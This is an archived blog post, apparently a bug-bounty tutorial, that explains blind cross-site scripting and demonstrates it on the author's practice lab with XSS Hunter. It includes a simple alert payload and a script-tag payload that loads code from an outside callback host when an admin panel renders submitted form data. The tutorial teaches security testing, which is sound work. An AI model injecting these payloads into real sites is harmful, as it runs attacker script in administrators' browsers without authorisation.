# THE BUG OFTEN IGNORED

- **Source URL:** https://faiyazhacks.medium.com/the-bug-often-ignored-blind-xss-1c93fac528ca?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20230204032032/https://faiyazhacks.medium.com/the-bug-often-ignored-blind-xss-1c93fac528ca
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/253 (id 253)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# THE BUG OFTEN IGNORED: BLIND XSS

# INTRODUCTION

Hi everyone! I hope you all are doing good and I’m so sorry for posting article after a very long time.

Before we dive deep in this article, Let me ask you a question, Have you ever tried to find a blind xss while doing bug bounty? As a beginner, I always ignore blind xss and it turns out that it was my one of the biggest mistakes!

Let us try to understand some simple terms before jumping in the main part.

# What is XSS?

In simple term, **It is a vulnerability that allows an attacker to embed their own malicious JavaScript code in the web application.** You can read more about it over [here](https://bepractical.tech/what-cross-site-scripting/).

A very common way to find XSS is:

1. Find an input field.
2. Inject your JavaScript code.(e.g \<script>alert(1)\</script>)
3. If it gets rendered as it is in the response then you have a xss!

Simple as that! Now let us try to understand how blind xss is different from normal xss.

# What is Blind XSS?

Blind XSS is a special kind of XSS where the payload will reflect on some other location rather than the same endpoint.

Let us consider an example. Suppose we have a contact us page. We fill our details in it. On submission, it redirected us to a page that says “Thanks for contacting us”. Now what? We can supply anything that we want in the contact us page but the application will only show us that “Thanks for contacting us”. While you may think that we cannot execute a JavaScript here, but chances are that there is some other page where our input is getting reflected.

For example:

1. We submitted our details on contact us page. (eg [http://vicitm.com/contact\_us).](<http://vicitm.com/contact_us).>)
2. We get a message saying “Thanks for contacting us.”
3. The admin visits an endpoint that displays all the details submitted by users through contact us page(https://victim.com/admin/contact\_details)
4. Now admin can contact each users individually through the data.

In this scenario, Our input is not reflecting in the “/contact\_us” endpoint but on the “/admin/contact\_details” endpoint. So, there is a chance that our xss payload will get executed over there.

I hope that you all now get an idea of what blind xss is. Let’s try to understand it by a demonstration.

# BLIND XSS: DEMONSTRATION

To find a blind xss vulnerability, we need to have an account on [xsshunter](https://xsshunter.com/). After that, Follow the steps below:

1. Visit [xss.bepractical.tech](https://xss.bepractical.tech)

2\. As you can see, We have a contact us page. First of all let us try to fill a normal input strings and then click on “Submit Query”

3\. Since our provided inputs are not reflecting, we have to use a blind xss payload.

4\. Now visit xsshunter and login to your account.

5\. Now, Click on the “Payloads” section.

6\. Let us select one of this payload. I am going to select the first one i.e

“>\<script src=[https://bepractical007.xss.ht](https://bepractical007.xss.ht)>\</script>

If this payload gets executed, then it will try to send a request on “https://bepractical007.xss.ht” and our xss hunter will be alerted.

7\. Finally, let’s use this payload in the input fields.

8\. Once these values gets submitted in the application, The xss payload will triggered in the admin’s panel if vulnerable.

9\. Now we need to access the admin’s panel to trigger the payload. We need to visit [https://xss.bepractical.tech/bepractical\_admin.](https://xss.bepractical.tech/bepractical_admin.)

10\. Now let’s move back to xsshunter and see what’s going over there. Click on XSS Fires.

11\. Perfect! Our blind xss payload successfully got triggered and we get the response in our xsshunter dashboard.

# VIDEO DEMONSTRATION

# CONCLUSION

I hope that you all have understood everything about blind xss. If there is any doubts or issues then please let me know in the comment section.

Also, If you want to practice or improve your account takeover skills then do checkout our labs which are based on real world scenario and are totally free!

Also, Join this telegram channel over [here](https://telegram.me/bepracticaltech) to discuss/learn/contribute in cybersecurity.

Let’s meet in another article.

./logout
